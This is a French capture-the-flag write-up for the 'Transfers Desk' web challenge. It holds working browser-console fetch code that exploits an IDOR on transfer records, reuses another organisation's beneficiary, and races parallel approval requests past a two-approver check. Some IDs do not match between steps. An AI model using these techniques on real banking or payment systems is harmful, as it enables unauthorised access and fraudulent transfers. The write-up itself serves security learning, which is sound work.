---
title: "ESIG Tech Arena CTF 2026 : Transfers Desk"
description: "IDOR plus une race condition sur un endpoint de double approbation."
date: 2026-10-02 12:00:00 +0000
categories: [Writeups, ESIG Tech Arena CTF 2026]
hidden: true
tags: [ctf, esig-tech-arena, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | ESIG Tech Arena CTF 2026 |
| **Catégorie** | Web |
| **Équipe** | Chibrax2000 |
| **Cible** | `https://transferdesk.ctf.esig.tg` |
| **Flag** | `EthACTF{b0la_then_t0ct0u_ch_settle_01}` |
| **Résolu par** | **Fendi** |

---

# Introduction

Le challenge **Transfers Desk** est une épreuve de cybersécurité axée sur l'exploitation de failles applicatives Web. L'objectif final est d'obtenir un document interne confidentiel généré après le traitement d'un virement spécifique.

La résolution repose sur l'exploitation combinée de trois faiblesses majeures :

1. Une mauvaise conversion des types d'identifiants (UUID transformés en nombres) dans le code frontend.
2. Un défaut de contrôle d'accès vertical et horizontal (IDOR) permettant de lire les détails de virements d'autres organisations.
3. Une vulnérabilité logique de type race condition et un contrôle d'approbation incomplet sur l'endpoint d'approbation des virements.

---

# 1. Création du compte

Aucun identifiant préexistant n'est fourni pour accéder à l'application. La première étape consiste à configurer un espace de travail personnel.

1. Sur la page d'accueil de l'application, cliquer sur le bouton de création d'espace de travail.
2. Renseigner les informations requises : nom complet, nom de l'organisation, email, mot de passe.
3. Procéder ensuite à la connexion avec ces nouveaux identifiants.

Après l'authentification, le tableau de bord par défaut contient un compte bancaire, un bénéficiaire standard, mais aucun virement ni document initial.

> 
> 
> 
> ![image.png](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_19.png)
{: .shadow .rounded-10 }
> 

> 
> 
> 
> ![image.png](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_20.png)
{: .shadow .rounded-10 }
> 

---

# 2. Analyse du frontend

Le code source JavaScript de l'application est accessible à l'adresse suivante :

```
https://transferdesk.ctf.esig.tg/js/app.js
```

L'analyse de ce fichier montre que la création d'un virement s'effectue via l'endpoint `POST /api/transfers`. Le code frontend d'envoi applique la structure suivante :

```jsx
{
  accountId: Number(fd.get("accountId")),
  beneficiaryId: Number(fd.get("beneficiaryId")),
  amount: Number(fd.get("amount")),
  reference: fd.get("reference"),
  memo: fd.get("memo")
}
```

Le dysfonctionnement majeur réside dans le fait que le champ `beneficiaryId` est attendu sous forme d'UUID (par exemple `0b279c7c-d0a8-4476-90a4-9a0d4afcdb82`). L'utilisation de la fonction `Number(...)` transforme cet identifiant textuel en `NaN` (Not a Number).

C'est cette erreur de conversion côté client qui fait échouer l'interface graphique avec l'erreur :

```
accountId, beneficiaryId and a positive amount are required
```

Pour contourner cette limitation, il est donc nécessaire d'interagir directement avec l'API à l'aide de requêtes personnalisées via la console du navigateur.

> 
> 
> 
> ![image.png](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_21.png)
{: .shadow .rounded-10 }
> 

>  Capture à insérer : message d'erreur "accountId, beneficiaryId and a positive amount are required" dans l'interface
> 

---

# 3. Récupération du jeton d'authentification

Le jeton d'accès JWT est stocké localement dans le stockage du navigateur. Il peut être récupéré via la console :

```jsx
localStorage.getItem("clearpath_token")
```

Pour faciliter les requêtes suivantes dans la console, une variable dédiée peut être initialisée :

```jsx
const token = localStorage.getItem("clearpath_token");
```

Toutes les requêtes adressées à l'API devront inclure l'en-tête d'autorisation approprié :

```
Authorization: Bearer <token>
```

> 
> 
> 
> ![image.png](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_22.png)
{: .shadow .rounded-10 }
> 

---

# 4. Découverte de la vulnérabilité IDOR

L'application permet de lister les virements via l'endpoint `GET /api/transfers`. Cependant, les détails complets d'un virement précis sont récupérables grâce à l'endpoint :

```
GET /api/transfers/:id
```

Le contrôle d'appartenance à l'organisation est insuffisant sur cet endpoint, ce qui caractérise une faille de type **IDOR** (Insecure Direct Object Reference). En testant de manière incrémentielle l'identifiant des virements via la console :

```jsx
const token = localStorage.getItem("clearpath_token");

const response = await fetch("/api/transfers/2", {
  headers: {
    Authorization: `Bearer ${token}`
  }
});

console.log(await response.json());
```

> Exécution de la requête ci-dessus dans la console, avec le résultat JSON affiché
> 
> 
> ![image.png](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_23.png)
{: .shadow .rounded-10 }
> 

L'inspection de la réponse pour le virement ciblé révèle des données sensibles appartenant à une autre structure :

```json
{
  "beneficiaryId": "0b887180-137e-4b69-a4fb-12cf344be27e",
  "beneficiaryName": "CH-SETTLE-01 · Central Clearing Window",
  "beneficiaryCategory": "settlement_window",
  "requiredApprovals": 2
}
```

Le bénéficiaire identifié (`0b887180-137e-4b69-a4fb-12cf344be27e`) est associé à la catégorie `settlement_window`. Cette catégorie présente un intérêt critique car son utilisation déclenche la génération d'un document interne spécial lors du traitement final.

---

# 5. Création d'un virement spécial

Bien que ce bénéficiaire appartienne à une organisation tierce, l'API accepte son UUID lors de l'initialisation d'un nouveau virement au sein de notre propre espace.

Dans un premier temps, l'identifiant du compte bancaire local est récupéré via l'endpoint `GET /api/accounts` .

> Requête `GET /api/accounts` et sa réponse contenant l'`accountId`
> 
> 
> ![image.png](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_24.png)
{: .shadow .rounded-10 }
> 

Ensuite, le virement est soumis directement en JavaScript :

```jsx
const token = localStorage.getItem("clearpath_token");

const response = await fetch("/api/transfers", {
  method: "POST",
  headers: {
    "Content-Type": "application/json",
    Authorization: `Bearer ${token}`
  },
  body: JSON.stringify({
    accountId: 124,
    beneficiaryId: "0b887180-137e-4b69-a4fb-12cf344be27e",
    amount: 1,
    reference: "FLAG-TRANSFER",
    memo: "settlement window release"
  })
});

const data = await response.json();
console.log(data);
```

> Exécution de la requête POST ci-dessus et réponse montrant `transfer.id = 126`
> 
> 
> ![image.png](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_25.png)
{: .shadow .rounded-10 }
> 

La réponse de l'API attribue un identifiant au nouveau virement (`transfer.id = 158`). Ce virement se trouve en état d'attente et requiert deux approbations.

---

# 6. Contournement de la double approbation

L'endpoint responsable de l'approbation est structuré ainsi :

```
POST /api/transfers/:id/approve
```

Le serveur incrémente le compteur d'approbations sans valider rigoureusement l'unicité des approbateurs distincts. Bien que le champ `uniqueApprovers` reste fixé à 1, le champ `currentApprovals` augmente à chaque appel reçu.

Il suffit d'envoyer un ensemble de requêtes simultanées pour satisfaire le seuil numérique requis :

```jsx
const token = localStorage.getItem("clearpath_token");

const requests = Array.from({ length: 8 }, () =>
  fetch("/api/transfers/157/approve", {
    method: "POST",
    headers: {
      Authorization: `Bearer ${token}`
    }
  })
);

await Promise.all(requests);
```

> Exécution des 8 requêtes parallèles dans la console
> 

Après l'exécution de ces requêtes parallèles, l'état du virement est mis à jour :

```json
{
  "status": "approved",
  "requiredApprovals": 2,
  "currentApprovals": 8,
  "uniqueApprovers": 1
}
```

> Réponse finale confirmant `"status": "approved"`
> 
> 
> ![image.png](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_26.png)
{: .shadow .rounded-10 }
> 

La condition numérique est ainsi validée, permettant de passer outre la restriction de multi-utilisateurs.

---

# 7. Traitement du virement et lecture du document

Une fois le virement validé, l'étape suivante consiste à déclencher son traitement via l'endpoint de traitement :

```jsx
const response = await fetch("/api/transfers/157/process", {
  method: "POST",
  headers: {
    Authorization: `Bearer ${token}`
  }
});

const data = await response.json();
console.log(data);
```

> Exécution de la requête de traitement et réponse contenant `documentId`
> 
> 
> ![image.png](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_27.png)
{: .shadow .rounded-10 }
> 

La réponse de l'API renvoie l'identifiant du document interne nouvellement généré :

```json
{
  "documentId": 55
}
```

Pour finir, la lecture du document s'effectue en effectuant une requête ciblée sur l'endpoint des documents :

```jsx
const response = await fetch("/api/documents/70", {
  headers: {
    Authorization: `Bearer ${token}`
  }
});

console.log(await response.json());
```

> Réponse finale du document contenant le flag
> 
> 
> ![image.png](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_28.png)
{: .shadow .rounded-10 }
> 
> ![image.png](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_29.png)
{: .shadow .rounded-10 }
> 

Le contenu du document récupéré expose la classification recherchée ainsi que le flag final :

```
Classification: settlement window release
Control seal (internal use only):
EthACTF{b0la_then_t0ct0u_ch_settle_01}
```

 **Et voilà ! Le FLAG apparaît !**

```
EthACTF{b0la_then_t0ct0u_ch_settle_01}
```

---

# Synthèse des vulnérabilités identifiées

| Vulnérabilité | Description |
| --- | --- |
| IDOR (Insecure Direct Object Reference) | Les ressources de type virement sont consultables via un identifiant numérique sans validation stricte de l'appartenance à l'organisation de l'utilisateur connecté. |
| Validation insuffisante des références | L'API autorise l'utilisation d'un `beneficiaryId` externe rattaché à une autre entité organisationnelle. |
| Race Condition / Contrôle d'unicité incomplet | Le serveur valide le volume global des approbations sans s'assurer de l'unicité des différents approbateurs, permettant à un utilisateur unique de valider un processus nécessitant plusieurs validations. |

---

# Congratulation !

**Challenge résolu avec succès par JSIAS▓**

**Merci de m'avoir lu ! (Спасибо за чтение !)**

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_30.png)
{: .shadow .rounded-10 }

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_31.png)
{: .shadow .rounded-10 }

---

*Challenge résolu par **Fendi***
